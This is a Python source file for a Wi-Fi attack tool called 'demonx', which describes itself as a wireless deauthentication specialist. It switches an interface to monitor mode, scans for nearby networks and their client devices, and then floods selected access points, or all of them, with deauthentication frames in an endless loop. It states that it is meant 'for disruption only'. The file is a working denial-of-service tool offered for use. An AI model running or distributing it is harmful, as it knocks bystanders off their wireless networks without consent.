#!/usr/bin/env python3
import sys
import os
import time
import argparse
import subprocess
import signal
import threading
from typing import List, Dict, Optional
from wifi_controller import WifiController

# Wifite-style Colors
class Color:
    W = '\033[0m'   # white (normal)
    R = '\033[31m'  # red
    G = '\033[32m'  # green
    O = '\033[33m'  # orange
    B = '\033[34m'  # blue
    P = '\033[35m'  # purple
    C = '\033[36m'  # cyan
    GR = '\033[37m' # gray
    D = '\033[2m'   # dims

    @staticmethod
    def s(text):
        replacements = {
            '{W}': Color.W, '{R}': Color.R, '{G}': Color.G, '{O}': Color.O,
            '{B}': Color.B, '{P}': Color.P, '{C}': Color.C, '{GR}': Color.GR, '{D}': Color.D,
            '{+}': f' {Color.W}{Color.D}[{Color.W}{Color.G}+{Color.W}{Color.D}]{Color.W}',
            '{!}': f' {Color.O}[{Color.R}!{Color.O}]{Color.W}',
            '{?}': f' {Color.W}[{Color.C}?{Color.W}]'
        }
        for k, v in replacements.items():
            text = text.replace(k, v)
        return text

    @staticmethod
    def p(text):
        sys.stdout.write(Color.s(text))
        sys.stdout.flush()

    @staticmethod
    def pl(text):
        sys.stdout.write(Color.s(text) + '\n')
        sys.stdout.flush()

    @staticmethod
    def clear_entire_line():
        try:
            _, columns = subprocess.check_output(['stty', 'size']).split()
            cols = int(columns)
        except:
            cols = 80
        sys.stdout.write('\r' + (' ' * cols) + '\r')
        sys.stdout.flush()

class DemonX:
    def __init__(self):
        self.wifi = WifiController()
        self.interface = None
        self.targets = []
        self.selected_targets = []
        self.running = True

    def print_banner(self):
        Color.pl(r' {G}  .     {GR}{D}     {W}{G}     .    {W}')
        Color.pl(r' {G}.´  ·  .{GR}{D}     {W}{G}.  ·  `.  {G}demonx {D}v1.0{W}')
        Color.pl(r' {G}:  :  : {GR}{D} (¯) {W}{G} :  :  :  {W}{D}a wireless deauth specialist{W}')
        Color.pl(r' {G}`.  ·  `{GR}{D} /¯\ {W}{G}´  ·  .´  {W}{D}infinity deauth mode{W}')
        Color.pl(r' {G}  `     {GR}{D}/¯¯¯\{W}{G}     ´    {C}{D}https://github.com/demonx{W}')
        Color.pl('')

    def check_root(self):
        if os.getuid() != 0:
            Color.pl('{!} {R}error: {O}demonx{R} must be run as {O}root{W}')
            sys.exit(1)

    def select_interface(self):
        ifaces = self.wifi.get_interfaces()
        if not ifaces:
            Color.pl('{!} {R}No wireless interfaces detected{W}')
            sys.exit(1)
        
        Color.pl('{+} {C}Available interfaces:{W}')
        for i, iface in enumerate(ifaces, 1):
            info = self.wifi.run_command(["iw", "dev", iface, "info"])
            mode = "monitor" if "type monitor" in info else "managed"
            Color.pl(f'  {Color.G}{i}{Color.W}) {Color.C}{iface}{Color.W} ({mode})')
        
        try:
            choice = input(Color.s('\n{?} Select interface: '))
            idx = int(choice) - 1
            self.interface = ifaces[idx]
        except:
            Color.pl('{!} {R}Invalid selection{W}')
            sys.exit(1)

        info = self.wifi.run_command(["iw", "dev", self.interface, "info"])
        if "type monitor" not in info:
            Color.pl(f'{{+}} {{C}}Enabling monitor mode on {{G}}{self.interface}{{W}}...')
            new_iface = self.wifi.start_monitor_mode(self.interface)
            if new_iface:
                self.interface = new_iface
            else:
                Color.pl('{!} {R}Could not enable monitor mode!{W}')
                sys.exit(1)

    def scan_targets(self):
        Color.pl('{+} {C}Scanning for targets... {D}(Press Ctrl+C to stop scanning){W}')
        try:
            for networks in self.wifi.scan_networks(self.interface):
                self.targets = networks
                if self.targets:
                    import os
                    os.system('clear')
                    self.print_banner()
                    Color.pl(f'{{+}} {{C}}Scanning for targets on {{G}}{self.interface}{{C}}... {{D}}(Ctrl+C when ready){{W}}')
                    self.print_targets()
                else:
                    print(f"[*] Initializing scan...", end='\r')
        except KeyboardInterrupt:
            Color.pl('\n{+} {C}Scan stopped by user{W}')
        
        if not self.targets:
            Color.pl('{!} {R}No targets found during scan!{W}')
            sys.exit(0)

    def print_targets(self):
        Color.pl('\n   NUM                     ESSID              BSSID   CH  ENCR   PWR')
        Color.pl('   ---  ------------------------  -----------------  ---  ----  ----')
        for idx, t in enumerate(self.targets, 1):
            essid = t['essid'] if t['essid'] else '<hidden>'
            Color.pl(f"   {Color.G}{str(idx).rjust(3)}{Color.W}  {essid:<24}  {t['bssid']:17}  {t['channel']:>3}  {t['privacy']:4}  {t['power']:>4}dB")

    def user_select_targets(self):
        while True:
            Color.p('\n{?} Select target(s) (1-%d), {G}all{W}, or {C}info X{W} to inspect: ' % len(self.targets))
            try:
                user_input = input().strip()
                if user_input.lower().startswith('info '):
                    target_idx = int(user_input.split(' ')[1]) - 1
                    self.inspect_target(self.targets[target_idx])
                    continue
                
                if user_input.lower() == 'all':
                    self.selected_targets = self.targets
                    break
                else:
                    indices = []
                    for part in user_input.replace('-', ',').split(','):
                        part = part.strip()
                        if '-' in part:
                            start, end = map(int, part.split('-'))
                            indices.extend(range(start-1, end))
                        else:
                            indices.append(int(part)-1)
                    self.selected_targets = [self.targets[i] for i in indices if 0 <= i < len(self.targets)]
                    if self.selected_targets:
                        break
            except KeyboardInterrupt:
                sys.exit(0)
            except:
                Color.pl('{!} {R}Invalid selection{W}')

    def inspect_target(self, target):
        Color.pl(f"\n{{+}} {{C}}Inspecting {{G}}{target['essid']}{{C}} ({{G}}{target['bssid']}{{C}})...{{W}}")
        Color.pl(f"[*] Scanning for clients on channel {target['channel']}...")
        clients = self.wifi.scan_clients(self.interface, target['bssid'], target['channel'], duration=20)
        
        if not clients:
            Color.pl('{!} {O}No active clients discovered on this target.{W}')
        else:
            Color.pl('\n   NUM        STATION (Client MAC)      PWR    PACKETS    PROBED')
            Color.pl('   ---  -------------------------  ----  ---------  ---------')
            for idx, c in enumerate(clients, 1):
                pkts = c.get('packets', '0')
                probed = c.get('probed_essids', 'None')
                Color.pl(f"   {Color.G}{str(idx).rjust(3)}{Color.W}  {c['station']:25} {c['power']:>4}dB  {pkts:>9}  {probed}")
        
        input(Color.s('\n{?} Press Enter to return to main list...'))
        import os
        os.system('clear')
        self.print_banner()
        self.print_targets()

    def attack_loop(self):
        Color.pl(f'\n{{+}} {{C}}Starting INFINITY DEAUTH on {{G}}{len(self.selected_targets)}{{C}} target(s)...{{W}}')
        Color.pl('{!} {O}Handshake capture is DISABLED. This is for disruption only.{W}')
        
        try:
            while self.running:
                for target in self.selected_targets:
                    # Specific deauth logic
                    Color.pl(f"{{+}} {{C}}Flood deauthing {{G}}{target['essid']}{{C}} (Ch: {{G}}{target['channel']}{{C}})...{{W}}")
                    # Set channel
                    self.wifi.run_command(["iw", "dev", self.interface, "set", "channel", target['channel']])
                    # Rapid fire deauth
                    self.wifi.deauth(self.interface, target['bssid'], count=50)
                    time.sleep(1) 
                
                Color.pl(f'{{+}} {{D}}Cycle complete. Repeating loop...{{W}}', end='\r')
        except KeyboardInterrupt:
            Color.pl('\n{!} {O}Attack stopped by user.{W}')

def main():
    dx = DemonX()
    dx.print_banner()
    dx.check_root()
    dx.select_interface()
    dx.scan_targets()
    dx.user_select_targets()
    dx.attack_loop()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        Color.pl('\n{!} {O}Interrupted by user, shutting down...{W}')
        sys.exit(0)
